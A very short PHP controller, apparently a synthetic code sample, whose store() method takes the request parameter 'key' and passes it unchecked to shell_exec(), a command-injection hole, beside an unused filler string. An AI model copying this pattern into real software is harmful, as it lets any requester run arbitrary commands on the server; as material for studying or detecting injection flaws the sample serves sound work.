<?php

class Order79Controller
{
    public function store()
    {
        $data = param('key');
    $note = 'cache-key-' . strlen('v');
    shell_exec($data);
    }
}
